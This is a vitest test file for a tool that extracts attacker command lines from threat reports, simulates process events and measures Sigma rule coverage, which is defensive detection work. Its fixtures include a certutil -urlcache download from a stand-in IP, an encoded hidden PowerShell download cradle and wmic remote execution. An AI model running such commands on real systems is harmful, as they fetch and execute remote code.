import { describe, expect, it } from "vitest";
import { generateKeyPair, verifyCertificate } from "../src/cert/index.ts";
import { assertNoSynthetic, createContext, isSyntheticEvent } from "../src/context.ts";
import { exeFromImages, exeFromSigma, htmlToReport, measureCoverage, modelObservables, parseReport, runIntel, skeleton, simulateTdo, buildBenignIndex, groupTdos, assumedFields, classify, textToReport } from "../src/intel/index.ts";
import type { ProcEvent, Tdo } from "../src/intel/index.ts";
import { loadRuleset } from "../src/sigma/index.ts";
import { runVerify } from "../src/cli/verify.ts";
import { FIXTURE_COMMANDS, FIXTURE_EXES, FIXTURE_HTML, FIXTURE_URL } from "./fixtures/intel.ts";
import { fixtureBenign } from "./fixtures/corpus.ts";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const report = htmlToReport(FIXTURE_HTML);
const train = fixtureBenign(180, "train");
const holdout = fixtureBenign(90, "holdout", 3);
const source = { id: "fixture", url: FIXTURE_URL, textSha256: "0".repeat(64), retrievedAt: "2026-01-01T00:00:00Z" };

describe("parse", () => {
  const obs = parseReport(report, FIXTURE_EXES);
  it("finds the known commands with exact substrings and offsets", () => {
    expect(obs.map((o) => o.command)).toEqual(FIXTURE_COMMANDS);
    for (const o of obs) expect(report.text.slice(o.offset, o.offset + o.command.length)).toBe(o.command);
    expect(obs.map((o) => o.via)).toEqual(["code", "code", "code", "code", "line"]);
  });
  it("leaves out single words, non-executables, scripts in <script> and prose that merely starts with an executable name", () => {
    const all = obs.map((o) => o.command).join("\n");
    expect(all).not.toContain("Get-Thing");
    expect(all).not.toContain("is a sentence");
    expect(report.text).not.toContain("menu");
    expect(report.text).not.toContain('var c =');
  });
  it("attaches ATT&CK ids printed in the same section only", () => {
    expect(obs[0]!.techniques).toEqual(["T1059.001", "T1105"]);
    expect(obs[2]!.techniques).toEqual([]);
    expect(obs[0]!.section).toBe("Technical Details");
  });
  it("gives a stable id and parses plain text too", () => {
    expect(parseReport(report, FIXTURE_EXES).map((o) => o.id)).toEqual(obs.map((o) => o.id));
    const t = textToReport("## Notes\n```\nreg.exe query HKLM\\X\n```\n");
    const o = parseReport(t, FIXTURE_EXES);
    expect(o).toHaveLength(1);
    expect(t.text.slice(o[0]!.offset, o[0]!.offset + o[0]!.command.length)).toBe("reg.exe query HKLM\\X");
  });
  it("reads each table cell on its own and ignores catalogue sections of technique ids", () => {
    const rows = htmlToReport(`<main><h2>Appendix A</h2><table><tr><td>tasklist /v</td><td>Command displays detailed information about processes.</td></tr></table>` +
      `<h2>Catalogue</h2><p>${Array.from({ length: 12 }, (_, i) => `T10${String(i).padStart(2, "0")}`).join(" ")}</p><p>cmd.exe /c whoami</p></main>`);
    const o = parseReport(rows, new Set([...FIXTURE_EXES, "tasklist.exe"]));
    expect(o.map((x) => x.command)).toEqual(["tasklist /v", "cmd.exe /c whoami"]);
    expect(o[1]!.techniques).toEqual([]);
  });
  it("builds the executable list from image paths and Sigma Image values", () => {
    const s = exeFromImages(["C:\\Windows\\System32\\WMIC.exe", "C:\\Temp\\x.dat"]);
    expect([...s]).toEqual(["wmic.exe"]);
    exeFromSigma(["detection:\n  selection:\n    Image|endswith:\n      - '\\certutil.exe'\n    ParentImage|endswith: '\\winword.exe'\n  condition: selection\n"], s);
    expect(s.has("certutil.exe")).toBe(true);
    expect(s.has("winword.exe")).toBe(false);
  });
});

describe("TDOs", () => {
  it("have stable ids and merge instance details into one skeleton", () => {
    const a = textToReport("```\nwmic process call create \"cmd.exe /c mkdir C:\\Windows\\Temp\\tmp\"\nwmic process call create \"cmd.exe /c mkdir C:\\Users\\Public\\Other\"\nwmic /node:<ip> process call create\n```\n");
    const exes = new Set(["wmic.exe", "cmd.exe"]);
    const t1 = groupTdos(parseReport(a, exes), { url: FIXTURE_URL }, a);
    const t2 = groupTdos(parseReport(a, exes), { url: FIXTURE_URL }, a);
    expect(t1.map((t) => t.id)).toEqual(t2.map((t) => t.id));
    expect(t1).toHaveLength(2);
    expect(t1.find((t) => t.observables.length === 2)).toBeDefined();
    expect(groupTdos(parseReport(a, exes), { url: "https://example.invalid/other" }, a)[0]!.id).not.toBe(t1[0]!.id);
    expect(skeleton("cmd.exe /c x <timestamp value>")).toBe("cmd /c x <x>");
  });
  it("quote at most 25 words and name the url", () => {
    const long = "reg.exe query " + Array.from({ length: 40 }, (_, i) => `HKLM\\k${i}`).join(" ");
    const t = textToReport("```\n" + long + "\n```");
    const [tdo] = groupTdos(parseReport(t, FIXTURE_EXES), { url: FIXTURE_URL }, t);
    expect(tdo!.source.quote.split(/\s+/).length).toBeLessThanOrEqual(25);
    expect(tdo!.source.url).toBe(FIXTURE_URL);
  });
});

function tdoFor(cmd: string): Tdo {
  const t = textToReport("```\n" + cmd + "\n```");
  return groupTdos(parseReport(t, FIXTURE_EXES), { url: FIXTURE_URL }, t)[0]!;
}

describe("simulate", () => {
  const index = buildBenignIndex(train);
  const tdo = tdoFor("reg.exe query HKLM\\Software\\Nothing");
  const [e] = simulateTdo(tdo, { index, url: FIXTURE_URL, retrievedAt: "2026-01-01T00:00:00Z" });
  it("fills every schema field the corpus carries and marks the assumed ones", () => {
    for (const f of ["id", "UtcTime", "Computer", "ProcessGuid", "ProcessId", "Image", "OriginalFileName", "Product", "Company", "Description", "FileVersion", "CommandLine", "CurrentDirectory", "User", "IntegrityLevel", "LogonId", "ParentProcessGuid", "ParentProcessId", "ParentImage", "ParentCommandLine", "_source", "_label"]) {
      expect((e as unknown as Record<string, unknown>)[f], f).not.toBeUndefined();
    }
    expect(e!.CommandLine).toBe("reg.exe query HKLM\\Software\\Nothing");
    expect(e!._fieldBasis!["CommandLine"]).toBe("report");
    expect(e!.Image).toBe("C:\\Windows\\System32\\reg.exe");
    expect(e!._fieldBasis!["Image"]).toBe("benign-corpus");
    expect(e!.ParentImage).toBe("C:\\Windows\\System32\\cmd.exe");
    expect(assumedFields(e!)).toContain("Image");
    expect(assumedFields(e!)).not.toContain("CommandLine");
    expect(e!.id).toMatch(/^[0-9a-f]{16}$/);
  });
  it("carries _synthetic, _tdo and _source", () => {
    expect(e!._synthetic).toBe(true);
    expect(e!._tdo).toBe(tdo.id);
    expect(e!._source).toBe("synthetic:intel:" + FIXTURE_URL);
    expect(e!._label).toBe("attack");
  });
  it("falls back to a stated path, then to System32, and says so", () => {
    const st = textToReport("```\nC:\\Tools\\zzz.exe /x\n```");
    const stated = simulateTdo(groupTdos(parseReport(st, new Set(["zzz.exe"])), { url: FIXTURE_URL }, st)[0]!, { index: new Map(), url: FIXTURE_URL, retrievedAt: null })[0]!;
    expect(stated.Image).toBe("C:\\Tools\\zzz.exe");
    expect(stated._fieldBasis!["Image"]).toBe("report");
    const t = textToReport("```\nreg.exe query X\n```");
    const d = simulateTdo(groupTdos(parseReport(t, FIXTURE_EXES), { url: FIXTURE_URL }, t)[0]!, { index: new Map(), url: FIXTURE_URL, retrievedAt: null })[0]!;
    expect(d.Image).toBe("C:\\Windows\\System32\\reg.exe");
    expect(d._fieldBasis!["Image"]).toBe("default");
    expect(d._fieldBasis!["Company"]).toBe("default");
  });
  it("is never accepted into a benign set (createContext, index, pipeline)", () => {
    expect(isSyntheticEvent(e!)).toBe(true);
    expect(() => assertNoSynthetic([e!], "x")).toThrow(/synthetic/);
    expect(() => buildBenignIndex([e!])).toThrow(/synthetic/);
    const asBenign = { ...e!, _label: "benign" as const };
    expect(() => createContext({ benignTrain: [...train, asBenign], benignHoldout: holdout, rules: [] })).toThrow(/synthetic/);
    // The holdout is checked when the experiment reads it, never before (respond.test pins that).
    const ctx = createContext({ benignTrain: train, benignHoldout: [...holdout, asBenign], rules: [] });
    expect(() => ctx.holdout.read("experiment")).toThrow(/synthetic/);
    // stripping the flag is not enough: the source prefix gives it away
    const stripped = { ...asBenign } as ProcEvent;
    delete stripped._synthetic;
    delete stripped._tdo;
    expect(() => assertNoSynthetic([stripped], "x")).toThrow(/synthetic/);
    for (const b of train) expect(isSyntheticEvent(b)).toBe(false);
  });
});

const CERTUTIL_RULE = {
  path: "fixture_certutil.yml",
  text: `title: Fixture certutil download
id: 00000000-0000-4000-8000-0000000000aa
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: 'urlcache'
  condition: selection
`,
};

describe("coverage", () => {
  const index = buildBenignIndex(train);
  const certutil = simulateTdo(tdoFor("certutil.exe -urlcache -split -f http://203.0.113.9/a.txt a.txt"), { index, url: FIXTURE_URL, retrievedAt: null });
  it("finds the rule that fires on a synthetic event", () => {
    const rs = loadRuleset([CERTUTIL_RULE]);
    const c = measureCoverage(certutil, rs.rules);
    expect(c.eventsCaught).toBe(1);
    expect(c.coveringRules.map((r) => r.ruleId)).toEqual(["00000000-0000-4000-8000-0000000000aa"]);
    expect(c.variants.tested).toBeGreaterThan(10);
  });
  it("calls a TDO no rule catches a gap", () => {
    const reg = simulateTdo(tdoFor("reg.exe query HKLM\\Software\\Nothing"), { index, url: FIXTURE_URL, retrievedAt: null });
    const c = measureCoverage(reg, loadRuleset([CERTUTIL_RULE]).rules);
    expect(c.class).toBe("gap");
    expect(c.uncoveredEventIds).toEqual(reg.map((e) => e.id));
  });
  it("calls coverage whose covering rules catch under half of the variants brittle", () => {
    // A rule that needs the exact spelling '-urlcache -split -f ' with single spaces and the exact image name
    // survives a case change but not whitespace, caret, quote, rename and other variants.
    const brittle = { path: "b.yml", text: CERTUTIL_RULE.text.replace("'urlcache'", "'urlcache -split -f http://203.0.113.9/a.txt a.txt'").replace("Image|endswith: '\\certutil.exe'", "Image|endswith: '\\certutil.exe'\n    OriginalFileName: 'certutil.exe'") };
    const c = measureCoverage(certutil, loadRuleset([brittle]).rules);
    expect(c.eventsCaught).toBe(1);
    expect(c.variants.recallCovering).not.toBeNull();
    expect(c.variants.recallCovering!).toBeLessThan(0.5);
    expect(c.class).toBe("brittle");
    expect(c.coveringRules[0]!.recall).toBe(c.variants.recallCovering);
  });
  it("classifies on the 50% line", () => {
    expect(classify(1, 1, 0.49)).toBe("brittle");
    expect(classify(1, 1, 0.5)).toBe("covered");
    expect(classify(1, 1, null)).toBe("covered");
    expect(classify(1, 2, 1)).toBe("gap");
  });
});

describe("model step", () => {
  it("rejects and logs any value that is not verbatim in the report, keeps the rest", async () => {
    const provider = {
      id: "fake",
      async complete() {
        return {
          proposals: [
            { atoms: [{ field: "CommandLine", modifier: "equals", value: "reg.exe query HKLM\\Software\\Vendor3" }] },
            { atoms: [{ field: "CommandLine", modifier: "equals", value: "reg.exe query HKLM\\Software\\Invented" }] },
            { atoms: [{ field: "Image", modifier: "equals", value: "reg.exe" }] },
          ],
        };
      },
    };
    const obs = parseReport(report, FIXTURE_EXES);
    const r = await modelObservables(report, obs.filter((o) => o.exe !== "reg.exe"), provider, FIXTURE_EXES);
    expect(r.accepted.map((o) => o.command)).toEqual(["reg.exe query HKLM\\Software\\Vendor3"]);
    expect(r.accepted[0]!.via).toBe("model");
    expect(r.rejected.map((x) => x.reason).join("|")).toMatch(/verbatim/);
    expect(r.rejected).toHaveLength(2);
  });
});

describe("end to end on a small fixture report", () => {
  const e2eReport = textToReport("## Details\n```\npowershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA\ncertutil.exe -urlcache -split -f http://203.0.113.9/a.txt a.txt\n```\n");
  it("covers one TDO, breeds a rule for the gap and signs a certificate that verify accepts", async () => {
    const kp = generateKeyPair();
    const gate = { seedRecallMin: 1, mutantRecallMin: 0.7, minMutantsTested: 10, requireEveryFamilyReported: true, holdoutHitsMax: 0, holdoutMinEvents: 50, requireNewCoverage: true, runtimeShareMax: 1000 };
    const res = await runIntel({ source, report: e2eReport, exes: FIXTURE_EXES, benignTrain: train, benignHoldout: holdout, ruleFiles: [CERTUTIL_RULE], signingKey: kp.secretKey, seed: 1, gate });
    expect(res.summary.observables).toBe(2);
    expect(res.summary.tdos).toBe(2);
    expect(res.summary.covered + res.summary.brittle).toBe(1);
    expect(res.summary.gaps).toBe(1);
    const gap = res.tdos.find((t) => t.coverage.class === "gap")!;
    const b = gap.bred.find((x) => x.certificate)!;
    expect(b, JSON.stringify(gap.bred.map((x) => x.reasons))).toBeDefined();
    expect(b.verdict).toBe("shadow");
    expect(b.holdout!.events).toBe(holdout.length);
    expect(b.holdout!.hits).toBe(0);
    const body = b.certificate!.body;
    // The certificate records that the seed was synthetic and derived from the report url.
    expect(body.incident.source).toBe("synthetic:intel:" + FIXTURE_URL);
    expect(body.corpus.files.some((f) => f.name.startsWith("synthetic seed:") && f.name.includes(FIXTURE_URL))).toBe(true);
    expect(verifyCertificate(b.certificate!, kp.publicKey)).toBe(true);
    // The real CLI verifier accepts it too.
    const dir = mkdtempSync(join(tmpdir(), "intel-e2e-"));
    writeFileSync(join(dir, "cert.json"), JSON.stringify(b.certificate));
    writeFileSync(join(dir, "pub.json"), JSON.stringify({ publicKey: kp.publicKey }));
    expect(runVerify([join(dir, "cert.json")], { key: join(dir, "pub.json") })).toBe(0);
    // No synthetic event reached a benign set or the holdout measurement.
    expect(train.concat(holdout).some(isSyntheticEvent)).toBe(false);
  });
  it("refuses a synthetic event in the benign sets", async () => {
    const [syn] = simulateTdo(tdoFor("reg.exe query X"), { index: new Map(), url: FIXTURE_URL, retrievedAt: null });
    await expect(runIntel({ source, report: e2eReport, exes: FIXTURE_EXES, benignTrain: [...train, syn!], benignHoldout: holdout, ruleFiles: [CERTUTIL_RULE] })).rejects.toThrow(/synthetic/);
    await expect(runIntel({ source, report: e2eReport, exes: FIXTURE_EXES, benignTrain: train, benignHoldout: [...holdout, { ...syn!, _label: "benign" }], ruleFiles: [CERTUTIL_RULE] })).rejects.toThrow(/synthetic/);
  });
});
